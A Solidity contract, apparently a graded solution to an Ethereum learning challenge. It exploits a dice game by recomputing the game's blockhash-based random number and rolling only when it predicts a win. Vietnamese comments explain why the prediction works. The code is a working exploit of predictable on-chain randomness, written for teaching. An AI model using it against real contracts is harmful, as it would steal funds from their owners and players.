pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);
    error EthTransferFailed(address to, uint256 amount);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;
    uint256 public constant ROLL_PRICE = 0.002 ether;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    /// Tính trước kết quả đúng như DiceGame sẽ tính, chỉ đổ xúc xắc khi chắc thắng.
    /// Làm được vì blockhash, địa chỉ và nonce đều công khai và giống nhau trong cùng giao dịch.
    function riggedRoll() external {
        uint256 available = address(this).balance;
        if (available < ROLL_PRICE) revert NotEnoughETH(ROLL_PRICE, available);

        bytes32 prevHash = blockhash(block.number - 1);
        // Phải dùng địa chỉ của DiceGame, không phải address(this)
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;
        console.log("\t", "   Predicted Roll:", roll);

        if (roll > 5) revert NotWinningRoll(roll);
        diceGame.rollTheDice{ value: ROLL_PRICE }();
    }

    function withdraw(address to, uint256 amount) external onlyOwner {
        uint256 available = address(this).balance;
        if (amount > available) revert InsufficientBalance(amount, available);

        (bool sent, ) = to.call{ value: amount }("");
        if (!sent) revert EthTransferFailed(to, amount);
    }

    /// Nhận tiền nạp vào và tiền thưởng từ DiceGame.
    receive() external payable {}
}
